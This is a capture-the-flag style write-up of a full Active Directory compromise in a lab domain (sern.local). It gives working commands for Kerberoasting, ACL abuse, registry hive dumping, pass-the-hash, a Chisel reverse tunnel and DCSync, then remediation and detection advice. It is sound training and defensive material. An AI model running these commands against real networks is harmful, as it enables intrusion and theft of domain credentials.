# HackSmarter Messenger — Active Directory Penetration Test Report

**Platform:** HackSmarter Challenge Lab  
**Lab:** Messenger  
**Domain:** `sern.local`  
**Assessment Date:** December 19, 2026  
**Prepared for:** Matt Hagerman
**Document:** `HackSmarter-Messenger-Writeup.md`

---

## 1. Executive Summary

The Messenger lab is a three-host Active Directory environment consisting of a domain controller (`DC01`), a file server (`FILESRV01`), and a messaging server (`MSGSRV01`). Starting from a single low-privileged domain credential (`kyoma`), full domain compromise was achieved through a chain of Kerberoasting, ACL abuse, credential discovery in an SMB share, unequal local-group privileges, local credential dumping, password reuse, an internal messaging service, and a domain-level ACL misconfiguration.

The final privilege obtained was `SERN\Administrator` on `DC01`, allowing retrieval of the root flag:

```text
***********************
```

### Attack Path Summary

```text
kyoma / FutureGadget17 (provided)
        |
        |-- Kerberoast SPN --> svc_backup / ibm.2000
        |
        |-- GenericWrite + AddSelf over FILE MANAGEMENT
        |        `--> add svc_backup to FILE MANAGEMENT
        |                 `--> FILESRV01: DEV + HR shares now readable
        |                          `--> DEV\ipython_notebook_config.py: ChipmunKid314
        |
        |-- Password spray --> nae / ChipmunKid314
        |        `--> WinRM access to FILESRV01
        |
        |-- Local privilege escalation on FILESRV01
        |        `--> svc_backup is member of local Backup Operators
        |        `--> RunasCs (svc_backup) + SeBackupPrivilege
        |        `--> Dump SAM + SYSTEM --> moeka NTLM hash
        |
        |-- Pass-the-hash as moeka --> WinRM to MSGSRV01
        |        `--> reminders.xls: moeka chat password SoTextMeMaybe2026!
        |        `--> Internal Output Messenger on 127.0.0.1:14123
        |        `--> Chisel reverse tunnel
        |        `--> #HELPDESK chat history: Braun / ILov3CRTBr4unTube!
        |
        |-- BloodHound: BRAUN has WriteDacl on SERN.LOCAL
        |        `--> Add DCSync rights --> dump Administrator NTLM hash
        |
        `-- Pass-the-hash as Administrator --> WinRM to DC01
                 `--> C:\Users\Administrator\Desktop\root.txt
```

---

## 2. Scope, Targets, and Initial Access

### 2.1 Targets

| Host | IP Address | Role | Open TCP Ports Observed |
|---|---|---|---|
| `DC01.sern.local` | `10.1.159.246` | Domain Controller | 53, 88, 135, 139, 389, 445, 3389, 5985 |
| `FILESRV01.sern.local` | `10.1.165.64` | File Server | 135, 445, 3389, 5985 |
| `MSGSRV01.sern.local` | `10.1.211.112` | Messaging Server | 139, 445, 3389, 5985 |

### 2.2 Provided Credentials

From `~/HackSmarter/messenger/creds.txt`:

```text
Username: kyoma
Password: FutureGadget17
```

### 2.3 Network Access

The lab was reachable through the provided OpenVPN configuration (`challenge_lab_messen.ovpn`). An OpenVPN instance was run in a dedicated container (`hsmessenger-vpn`), creating tunnel interface `tun2` with local address `10.200.146.159/16`. ICMP to targets was filtered, so all host validation and enumeration was performed over TCP.

---

## 3. Reconnaissance and Enumeration

### 3.1 Port Scanning

A targeted TCP scan of common Active Directory, SMB, RDP, and WinRM ports was performed against all three hosts:

```bash
nmap --privileged -Pn -n -sT \
  -p 53,88,135,139,389,445,3389,5985 \
  --open --max-retries 1 --host-timeout 90s -T4 \
  10.1.159.246 10.1.165.64 10.1.211.112 \
  -oN recon/nmap_keyports.txt
```

Key observations:

- `10.1.159.246` exposed LDAP (389), Kerberos (88), DNS (53), SMB (445), RDP (3389), and WinRM (5985), identifying it as the domain controller.
- `10.1.165.64` and `10.1.211.112` exposed SMB, RDP, and WinRM.
- SMB signing was reported as enabled on `DC01` and disabled on `FILESRV01` and `MSGSRV01`.
- LDAP on `DC01` was reported as `signing:None (channel binding:No TLS cert)`.

### 3.2 SMB Enumeration as `kyoma`

Using the provided domain credentials:

```bash
nxc smb 10.1.159.246 10.1.165.64 10.1.211.112 \
  -u kyoma -p 'FutureGadget17' --shares
```

Results:

- `DC01`: `IPC$`, `NETLOGON`, and `SYSVOL` were readable.
- `FILESRV01`: `DEV` and `HR` shares existed but were not accessible to `kyoma`.
- `MSGSRV01`: no non-default readable shares.

Domain users were enumerated successfully:

```bash
nxc smb 10.1.159.246 -u kyoma -p 'FutureGadget17' --users
```

Relevant accounts:

```text
Administrator
Guest
krbtgt
kyoma
nae
moeka
braun
svc_backup
```

Password policy enumeration showed that account lockout was not configured:

```text
Minimum password length: 7
Password Complexity Flags: 000001
Account Lockout Threshold: None
```

The lack of a lockout threshold made a controlled password spray feasible.

### 3.3 LDAP and Active Directory Enumeration

LDAP description enumeration returned only default accounts and did not disclose credentials:

```bash
nxc ldap 10.1.159.246 -u kyoma -p 'FutureGadget17' --get-desc-users
```

An ADCS enumeration query did not identify an ADCS enrollment service. BloodHound collection was then performed with `kyoma` credentials, resulting in the domain data set stored under `recon/bloodhound/` and `recon/20261219095742_bloodhound.zip`.

BloodHound statistics from `recon/bloodhound.log`:

```text
Found AD domain: sern.local
Found 3 computers
Found 9 users
Found 53 groups
Found 2 gpos
Found 2 ous
Found 19 containers
Found 0 trusts
```

---

## 4. Initial Credential Abuse and ACL Escalation

### 4.1 Kerberoasting `svc_backup`

BloodHound and SPN enumeration identified a service account with an SPN:

```text
ServicePrincipalName      Name        PasswordLastSet
------------------------  ----------  --------------------------
LegacyBackup/sern.local   svc_backup  2026-10-07 10:30:57
```

A Kerberos TGS request was made for the account:

```bash
GetUserSPNs.py sern.local/kyoma:FutureGadget17 \
  -dc-ip 10.1.159.246 -request \
  -outputfile loot/svc_backup_tgs.hash
```

The extracted TGS-REP hash was cracked offline with John the Ripper and `rockyou.txt`:

```text
ibm.2000
```

This yielded the `svc_backup` credential pair:

```text
sern.local\svc_backup : ibm.2000
```

### 4.2 ACL Abuse: `svc_backup` → `FILE MANAGEMENT`

BloodHound ACL analysis revealed that `svc_backup` held explicit permissions over the `FILE MANAGEMENT` group:

```text
SVC_BACKUP --GenericWrite--> FILE MANAGEMENT@SERN.LOCAL
SVC_BACKUP --AddSelf--> FILE MANAGEMENT@SERN.LOCAL
```

`AddSelf` allows the principal to add itself to the target group. The group modification was performed with `bloodyAD`:

```bash
bloodyAD --host 10.1.159.246 -d sern.local \
  -u svc_backup -p 'ibm.2000' \
  add groupMember 'file management' svc_backup
```

Output:

```text
[+] svc_backup added to file management
```

### 4.3 SMB Share Access after Group Membership Change

Re-enumerating SMB shares as `svc_backup` demonstrated the effect of membership in `FILE MANAGEMENT`:

Before:

```text
FILESRV01:
  ADMIN$   READ
  C$       READ,WRITE (SUBDIR)
  DEV      (no access)
  HR       (no access)
```

After:

```text
FILESRV01:
  ADMIN$   READ
  C$       READ,WRITE (SUBDIR)
  DEV      READ,WRITE
  HR       READ,WRITE
```

`C$` access already existed for `svc_backup` before the group membership change (observed in the before/after comparison). The `FILE MANAGEMENT` membership granted access to the `DEV` and `HR` shares.

### 4.4 Credential Discovery in the `DEV` Share

The `DEV` and `HR` shares were accessed with Impacket's `smbclient.py`:

```bash
smbclient.py 'sern.local/svc_backup:ibm.2000@10.1.165.64'
```

Contents of `DEV` included Jupyter notebooks, a PDF, and a Python configuration file:

```text
eigenstates.ipynb
heat_equation_2d.ipynb
ipython_notebook_config.py
Modeling and Simulation in Python.pdf
Rossler_attractor.ipynb
schrodinger_equation.ipynb
```

The file `ipython_notebook_config.py` contained a plaintext password:

```python
password = "ChipmunKid314"
```

The `HR` share contained only HR documents (consent forms, recruiting workbook, NDA) and did not provide credentials.

### 4.5 Password Spray → `nae`

Because the password policy had no lockout threshold, the recovered password was sprayed across the enumerated domain accounts:

```bash
nxc smb 10.1.159.246 -u recon/domain_users.txt -p 'ChipmunKid314' \
  --continue-on-success
```

A single valid match was returned:

```text
[+] sern.local\nae:ChipmunKid314
```

WinRM authentication checks across the three hosts showed access only to `FILESRV01`:

```bash
nxc winrm recon/targets.txt -u nae -p 'ChipmunKid314'
```

Result:

```text
FILESRV01  [+] sern.local\nae:ChipmunKid314 (Pwn3d!)
DC01       [-] sern.local\nae:ChipmunKid314
MSGSRV01   [-] sern.local\nae:ChipmunKid314
```

`nae` was a member of the local `Remote Management Users` group on `FILESRV01`:

```text
net localgroup "Remote Management Users"
Members:
  SERN\nae
```

---

## 5. Privilege Escalation on FILESRV01

### 5.1 Local Group Discovery

Enumeration of local groups on `FILESRV01` as `nae` identified an important privilege assignment:

```text
net localgroup "Backup Operators"
Members:
  SERN\svc_backup
```

`svc_backup` was therefore a member of the local `Backup Operators` group on `FILESRV01`. Its token could be given `SeBackupPrivilege` and `SeRestorePrivilege`, which permit reading files and registry hives that are normally restricted, including the local SAM database.

`nae` itself had only a standard filtered token (`SeChangeNotifyPrivilege`, `SeIncreaseWorkingSetPrivilege`), and the local `administrators` group contained only `Administrator` and `SERN\Domain Admins`.

### 5.2 Running as `svc_backup` with RunasCs

To obtain a token for `svc_backup` from the `nae` WinRM session, `RunasCs_2023.exe` was uploaded to `C:\temp` on `FILESRV01`. The command below requested a network-cleartext logon token and used `--bypass-uac` to obtain a non-filtered token:

```powershell
& 'C:\temp\RunasCs_2023.exe' svc_backup ibm.2000 `
  'powershell.exe -NoProfile -ExecutionPolicy Bypass -File C:\temp\sebackup_dump.ps1' `
  --bypass-uac --logon-type 8
```

The target-side log confirmed the resulting identity and privileges:

```text
whoami: SERN\svc_backup
Enabled SeBackupPrivilege: True
Enabled SeRestorePrivilege: True

SeBackupPrivilege             Back up files and directories  Enabled
SeRestorePrivilege            Restore files and directories  Enabled
SeShutdownPrivilege           Shut down the system           Enabled
SeChangeNotifyPrivilege       Bypass traverse checking       Enabled
SeIncreaseWorkingSetPrivilege Increase a process working set Enabled
```

### 5.3 Registry Hive Dumping with SeBackupPrivilege

The embedded PowerShell script `sebackup_dump.ps1` enabled `SeBackupPrivilege` and `SeRestorePrivilege` via `AdjustTokenPrivileges` and then saved registry hives using `reg save`:

```text
reg save HKLM\SAM    C:\temp\SAM     -> exit=0 (success)
reg save HKLM\SYSTEM C:\temp\SYSTEM  -> exit=0 (success)
reg save HKLM\SECURITY C:\temp\SECURITY -> exit=1 (Access is denied)
```

The `SAM` and `SYSTEM` hives were retrieved from `C:\temp` over SMB using the `svc_backup` account:

```bash
smbclient.py 'sern.local/svc_backup:ibm.2000@10.1.165.64'
use C$
cd temp
get SAM
get SYSTEM
get sebackup_dump.log
```

### 5.4 Local Credential Extraction

The hives were parsed offline with Impacket `secretsdump.py`:

```bash
secretsdump.py -sam SAM -sys SYSTEM LOCAL
```

Relevant output:

```text
Target system bootKey: 0x9f6f3c854f7b832790ebd8675aa969ca
Administrator:500:aad3b435b51404eeaad3b435b51404ee:4b775b02eb64f1b6f39136fadee7d097:::
moeka:1000:aad3b435b51404eeaad3b435b51404ee:3db7b1172736f9269dc00118e536a07b:::
```

The local `moeka` hash was used for pass-the-hash. The later-discovered plaintext password `SoTextMeMaybe2026!` matches this NTLM hash, confirming password reuse between the local `FILESRV01` account and the domain `moeka` account.

---

## 6. Lateral Movement to MSGSRV01

### 6.1 Pass-the-Hash as `moeka`

The `moeka` NTLM hash was used directly for WinRM authentication on `MSGSRV01`:

```bash
nxc winrm 10.1.211.112 -u moeka -H 3db7b1172736f9269dc00118e536a07b
```

Result:

```text
[+] sern.local\moeka:3db7b1172736f9269dc00118e536a07b (Pwn3d!)
```

On `MSGSRV01`, `moeka` was a member of `BUILTIN\Remote Management Users` but was not a local administrator. This was confirmed with:

```text
whoami /groups
-> BUILTIN\Remote Management Users

net localgroup administrators
-> Administrator
-> SERN\Domain Admins
```

### 6.2 Credential Discovery: `reminders.xls`

The `moeka` desktop contained a spreadsheet named `reminders.xls`:

```text
C:\Users\moeka\Desktop\reminders.xls    31744 bytes
```

The file was downloaded via WinRM and converted to CSV:

```bash
xls2csv loot/reminders.xls > loot/reminders.csv
```

Contents:

```text
"My Credentials",,
"moeka","SoTextMeMaybe2026!","computer and chat"
"roundertexter","Password123!Oops","gaming account"
```

This provided the plaintext Output Messenger credentials for the chat account:

```text
moeka / SoTextMeMaybe2026!
```

### 6.3 Internal Output Messenger Service

`netstat -ano` on `MSGSRV01` showed internal services listening on ports 14121–14124:

```text
TCP    0.0.0.0:14121    LISTENING    3860
TCP    0.0.0.0:14122    LISTENING    3860
TCP    0.0.0.0:14123    LISTENING    4
TCP    0.0.0.0:14124    LISTENING    2148
```

A local request to port 14123 returned a redirect to the Output Messenger web application:

```text
HTTP/1.1 302 Found
Location: http://127.0.0.1:14123/ombro/index.html
Server: Microsoft-HTTPAPI/2.0
```

Direct access to `http://10.1.211.112:14123/` from Kali timed out, and `moeka` lacked local administrator rights to add a port proxy or firewall rule. Access was therefore obtained through a reverse tunnel.

### 6.4 Pivoting with Chisel

A Chisel server was started on the Kali side:

```bash
./chisel_server server --reverse --socks5 \
  --host 10.200.146.159 --port 8081 -v
```

A Windows Chisel client was uploaded to `MSGSRV01` and launched in the context of `moeka`. Because ordinary `Start-Process`, WMI process creation, and scheduled tasks either failed with access denied or were terminated by WinRM job-object cleanup when the WinRM command exited, the client was launched through `RunasCs_2023.exe` while keeping the initiating WinRM command alive:

```powershell
& 'C:\Users\moeka\AppData\Local\Temp\RunasCs_2023.exe' `
  moeka 'SoTextMeMaybe2026!' `
  'cmd /c C:\Users\moeka\AppData\Local\Temp\start_chisel_moeka.bat' `
  -d sern.local -l 8 -t 3600000 --bypass-uac
```

The batch file ran:

```cmd
"C:\Users\moeka\AppData\Local\Temp\chisel.exe" client -v 10.200.146.159:8081 R:127.0.0.1:14123:127.0.0.1:14123 R:socks
```

The Chisel server established a reverse tunnel:

```text
server: session#3: tun: Created (SOCKS enabled)
server: session#3: tun: proxy#R:127.0.0.1:14123=>14123: Listening
server: session#3: tun: proxy#R:127.0.0.1:1080=>socks: Listening
server: session#3: tun: SSH connected
```

Local listeners were confirmed on Kali:

```text
127.0.0.1:14123
127.0.0.1:1080
```

### 6.5 Output Messenger Web Interface and Chat History Leak

The internal web application was then reached through the tunnel:

```text
http://127.0.0.1:14123/ombro/index.html
```

The login page (Output Messenger, `Microsoft-HTTPAPI/2.0`) was accessed in a browser and authenticated with:

```text
moeka / SoTextMeMaybe2026!
```

After login, the `Chat Room -> Helpdesk` conversation was opened. The history contained messages from October 9 at 11:50–11:52 AM:

```text
Join a device to a domain
...
Use the following when asked for credentials to join the new lab computers to the domain:
Braun
Password: ILov3CRTBr4unTube!
```

This disclosed the domain credential:

```text
braun / ILov3CRTBr4unTube!
```

---

## 7. Domain Compromise

### 7.1 BloodHound: Domain-Level `WriteDacl`

BloodHound ACL analysis identified that `BRAUN` had `WriteDacl` over the domain object:

```text
BRAUN --WriteDacl--> SERN.LOCAL
```

`WriteDacl` over the domain allows modification of the domain's access control list, including granting a principal the replication rights required for DCSync.

### 7.2 Adding DCSync Rights as `braun`

The DCSync ACE was added with `bloodyAD`:

```bash
bloodyAD --host 10.1.159.246 -d sern.local \
  -u braun -p 'ILov3CRTBr4unTube!' \
  add dcsync braun
```

Output:

```text
[+] braun is now able to DCSync
```

### 7.3 Dumping the Domain Administrator Hash

The `Administrator` account hash was extracted from the domain using DCSync:

```bash
secretsdump.py -just-dc-user Administrator \
  'sern.local/braun:ILov3CRTBr4unTube!@10.1.159.246'
```

Output:

```text
[*] Using the DRSUAPI method to get NTDS.DIT secrets
Administrator:500:aad3b435b51404eeaad3b435b51404ee:9fff01c23d9f670194854a646b6eb554:::
```

The NTLM hash for the domain Administrator account was:

```text
9fff01c23d9f670194854a646b6eb554
```

### 7.4 Accessing DC01 and Retrieving the Root Flag

The Administrator hash was used for pass-the-hash WinRM access to the domain controller:

```bash
nxc winrm 10.1.159.246 -u Administrator -H 9fff01c23d9f670194854a646b6eb554 \
  -X "whoami; hostname; Get-ChildItem 'C:\Users\Administrator\Desktop' -Force"
```

The session was confirmed as `SERN\Administrator` on `DC01`:

```text
sern\administrator
DC01
```

The Administrator desktop contained `root.txt` (32 bytes):

```text
Name        Length LastWriteTime
----        ------ -------------
desktop.ini    282 5/21/2026 9:15:09 AM
root.txt        32 10/9/2026 12:46:43 PM
```

The file was read and also downloaded to `loot/root.txt`:

```bash
nxc winrm 10.1.159.246 -u Administrator \
  -H 9fff01c23d9f670194854a646b6eb554 \
  --get-file 'C:\Users\Administrator\Desktop\root.txt' loot/root.txt
```

Contents:

```text
************************
```

**Root flag: `************************`**

---

## 8. Findings Summary

| # | Finding | Affected Asset(s) | Severity | Evidence |
|---|---|---|---|---|
| 1 | Kerberoastable service account with weak password (`svc_backup` / `ibm.2000`) | `sern.local` / `DC01` | High | `loot/kerberoast_output.txt`, `loot/svc_backup_crack.log` |
| 2 | ACL misconfiguration: `svc_backup` has `GenericWrite` and `AddSelf` over `FILE MANAGEMENT` | `sern.local` | High | `recon/bh_groups.txt` |
| 3 | Plaintext credentials stored in `DEV\ipython_notebook_config.py` (`ChipmunKid314`) | `FILESRV01` | High | `loot/DEV/ipython_notebook_config.py` |
| 4 | Password reuse and lack of account lockout allowed password spray to disclose `nae` credentials | `DC01`, `FILESRV01` | High | `recon/nxc_smb_spray_chipmun.txt`, `recon/nxc_smb_passpol.txt` |
| 5 | `svc_backup` in local `Backup Operators` group; `SeBackupPrivilege` enabled through `RunasCs` allowed SAM/SYSTEM hive dump | `FILESRV01` | High | `evidence/nae_read_dump_log.txt`, `loot/FILESRV01_sam_dump.txt` |
| 6 | Local/domain password reuse for `moeka`; reuse of NTLM hash enabled WinRM pass-the-hash | `FILESRV01`, `MSGSRV01` | High | `loot/FILESRV01_sam_dump.txt`, `recon/nxc_winrm_moeka.txt` |
| 7 | Credentials disclosed in Output Messenger `#HELPDESK` chat history (`braun` / `ILov3CRTBr4unTube!`) | `MSGSRV01` | High | `evidence/ombro_helpdesk_text.txt` |
| 8 | Domain-level `WriteDacl` for `BRAUN` allowed adding DCSync rights and dumping domain hashes | `sern.local` / `DC01` | Critical | `recon/bh_groups.txt`, `loot/domain_admin_dcsync.txt` |
| 9 | No account lockout threshold; weak-minimum-length policy (7 characters) | `sern.local` | Medium | `recon/nxc_smb_passpol.txt` |
| 10 | SMB signing disabled on member servers (`FILESRV01`, `MSGSRV01`) | `FILESRV01`, `MSGSRV01` | Medium | `recon/nxc_smb_kyoma_shares.txt` |
| 11 | LDAP signing not enforced and channel binding not configured on DC LDAP | `DC01` | Low/Medium | `recon/nxc_ldap_getdesc.txt` |

---

## 9. Remediation and Recommendations

### 9.1 Service Account and Kerberos Hardening

- Replace the `svc_backup` user account with a Group Managed Service Account (gMSA) using a long, randomly generated password.
- Remove unnecessary SPNs from user accounts; avoid accounts that are both privileged locally and Kerberoastable.
- Use strong, unique passwords for service accounts and monitor for anomalous TGS requests (`4769`, RC4 encryption downgrades, single-account SPN requests).
- Enforce AES encryption for Kerberos where possible and monitor legacy RC4 service ticket requests.

### 9.2 ACL and Tiering Remediation

- Remove `svc_backup`'s `GenericWrite` and `AddSelf` permissions over `FILE MANAGEMENT`.
- Remove `BRAUN`'s `WriteDacl` permission on the domain root. Domain-level `WriteDacl` is effectively equivalent to domain compromise because it allows DCSync rights to be granted.
- Perform regular ACL reviews with tools such as BloodHound and PingCastle; restrict `WriteDacl`, `WriteOwner`, `GenericWrite`, `GenericAll`, `AddSelf`, `DCSync`, and `ForceChangePassword` rights to Tier-0 administrators.
- Implement administrative tiering and Protected Users for privileged accounts.

### 9.3 Credential and Share Hygiene

- Remove plaintext credentials from files on shared drives; rotate `ChipmunKid314` and any credentials discovered in `DEV`.
- Restrict `DEV` and `HR` share permissions to the minimum required business groups; remove broad `FILE MANAGEMENT` access.
- Disable password authentication in Jupyter configuration or use a secrets manager/token-based mechanism.
- Prevent password reuse between local and domain accounts; deploy Windows LAPS for local administrator and user password rotation.
- Enforce a password policy with an appropriate lockout threshold and alerting on failed authentication bursts.

### 9.4 Local Privilege and Credential Dumping Mitigation

- Audit local group membership, especially `Backup Operators`, `Administrators`, and `Remote Management Users`, on every host.
- Restrict `SeBackupPrivilege` and `SeRestorePrivilege` to dedicated backup accounts and enforce Credential Guard/LSA protection where supported.
- Monitor registry hive save operations, access to `HKLM\SAM` and `HKLM\SYSTEM`, and unusual `reg save` command execution.
- Use LAPS to ensure local account passwords are unique and rotated.

### 9.5 Messaging and Internal Service Security

- Do not transmit credentials in chat systems; rotate `ILov3CRTBr4unTube!` and audit chat history for other secrets.
- Restrict access to the Output Messenger administration/web interface to trusted management hosts only; do not expose internal services solely through host-level firewall rules.
- Enforce multi-factor authentication and least privilege for chat accounts; monitor new-device login alerts and administrative access.
- Segment internal services and monitor for tunneling or anomalous outbound connections (for example, reverse tunnels from servers).

### 9.6 Detection Opportunities

- Kerberoasting: monitor event ID `4769` for RC4 service ticket requests and high-volume SPN requests.
- ACL modifications: monitor directory service changes (`5136`) on the domain root and groups such as `FILE MANAGEMENT`.
- Group membership changes: alert on additions to privileged groups (`Backup Operators`, `Domain Admins`, `Remote Management Users`).
- DCSync: monitor event ID `4662` for `DS-Replication-Get-Changes` and `DS-Replication-Get-Changes-All` rights.
- Credential dumping: monitor `reg save` of SAM/SYSTEM/SECURITY, suspicious access to `lsass.exe`, and hive file creation in temporary directories.
- Lateral movement: monitor WinRM logons (`5985`) from unexpected hosts, pass-the-hash indicators, and NTLM authentication anomalies.

---

## 10. Notes and Lab Variations

- Live BloodHound data showed that `svc_backup` already had an SPN (`LegacyBackup/sern.local`) and was directly Kerberoastable. The `kyoma -> nae` generic-write/targeted-Kerberoast path described in some walkthroughs was therefore not required in this lab instance.
- The privilege escalation from `nae` on `FILESRV01` was performed with `RunasCs_2023.exe` and a custom PowerShell script that explicitly enabled `SeBackupPrivilege`/`SeRestorePrivilege` and saved the registry hives with `reg save`. Earlier attempts with other RunasCs builds failed on .NET compatibility or produced no output.
- Access to the internal Output Messenger service on `MSGSRV01` was achieved with a reverse Chisel tunnel held open through a long-running `RunasCs` WinRM command. Ordinary background process creation was terminated by WinRM job-object cleanup because `moeka` lacked local administrator rights for alternative persistence or port-proxy methods.
- `moeka` is not a local administrator on `MSGSRV01`; it is a member of `Remote Management Users` only. The `Pwn3d!` WinRM indication from NetExec reflected command execution capability, not administrative privileges on the host.

---

## Appendix A: Credentials and Hashes Recovered

| Account | Secret | Source |
|---|---|---|
| `kyoma` | `FutureGadget17` | Provided in `creds.txt` |
| `svc_backup` | `ibm.2000` | Kerberoast TGS + John/rockyou |
| `nae` | `ChipmunKid314` | `DEV\ipython_notebook_config.py` + password spray |
| `FILESRV01\moeka` (local) | NTLM `3db7b1172736f9269dc00118e536a07b` | SAM/SYSTEM dump |
| `moeka` (domain) | `SoTextMeMaybe2026!` | `reminders.xls`; matches NTLM hash above |
| `roundertexter` | `Password123!Oops` | `reminders.xls` (gaming account) |
| `braun` | `ILov3CRTBr4unTube!` | Output Messenger `#HELPDESK` chat history |
| `SERN\Administrator` | NTLM `9fff01c23d9f670194854a646b6eb554` | DCSync via `braun` |

Additional hash recovered but not required for the path:

```text
FILESRV01 local Administrator NTLM: 4b775b02eb64f1b6f39136fadee7d097
```

## Appendix B: Key Evidence and Artifacts

All task files are stored under `~/HackSmarter/messenger/`.

| Artifact | Description |
|---|---|
| `recon/nmap_keyports.txt` | Initial port scan results |
| `recon/nxc_smb_kyoma_shares.txt` | SMB share enumeration as `kyoma` |
| `recon/nxc_smb_users.txt` | Domain user enumeration |
| `recon/nxc_smb_passpol.txt` | Domain password policy |
| `recon/nxc_ldap_getdesc.txt` | LDAP description enumeration |
| `recon/nxc_ldap_adcs.txt` | ADCS enumeration attempt |
| `recon/bh_groups.txt` | BloodHound effective ACL summary |
| `recon/bh_acl_summary.txt` | BloodHound ACL details |
| `recon/bloodhound.log` | BloodHound collection summary |
| `loot/kerberoast_output.txt` | SPN enumeration output |
| `loot/svc_backup_tgs.hash` | Kerberoast TGS hash |
| `loot/svc_backup_crack.log` | John cracking result (`ibm.2000`) |
| `loot/DEV/ipython_notebook_config.py` | Recovered credential file |
| `loot/HR/` | Downloaded HR share documents |
| `artifacts/sebackup_dump.ps1` | PowerShell script used to enable SeBackupPrivilege/SeRestorePrivilege and dump hives |
| `recon/nxc_smb_spray_chipmun.txt` | Password spray results (`nae`) |
| `recon/nxc_winrm_nae.txt` | WinRM access check for `nae` |
| `evidence/nae_read_dump_log.txt` | SeBackupPrivilege and hive dump log |
| `loot/FILESRV01_hives/SAM`, `SYSTEM` | Dumped local registry hives |
| `loot/FILESRV01_sam_dump.txt` | Local SAM hash extraction (`moeka`) |
| `recon/nxc_winrm_moeka.txt` | WinRM access as `moeka` on `MSGSRV01` |
| `loot/reminders.xls` | `moeka` desktop credential spreadsheet |
| `loot/reminders.csv` | Converted spreadsheet contents |
| `evidence/moeka_netstat_1412x.txt` | Internal Output Messenger port enumeration |
| `evidence/moeka_curl_14123.txt` | Redirect to `/ombro/index.html` |
| `evidence/chisel_server_v2.log` | Chisel reverse tunnel log |
| `evidence/ombro_helpdesk_text.txt` | Output Messenger `#HELPDESK` chat contents |
| `evidence/bloodyad_dcsync_braun.txt` | DCSync rights granted to `braun` |
| `loot/domain_admin_dcsync.txt` | DCSync dump containing Administrator hash |
| `evidence/dc01_admin_enum.txt` | DC01 Administrator desktop enumeration |
| `evidence/dc01_get_root_flag.txt` | Root flag download log |
| `loot/root.txt` | Root flag file from DC01 |
| `loot/root_flag.txt` | Root flag value |

## Appendix C: Tools Used

- OpenVPN + Docker (lab connectivity)
- Nmap
- NetExec (`nxc`) SMB, LDAP, WinRM modules
- BloodHound.py + BloodHound data analysis scripts
- Impacket `GetUserSPNs.py`, `secretsdump.py`, `smbclient.py`
- John the Ripper
- `bloodyAD`
- `RunasCs_2023.exe`
- Custom `sebackup_dump.ps1` PowerShell script
- Chisel 1.10.1
- `xls2csv`
- `agent-browser` (Output Messenger web UI)

---

*End of report.*
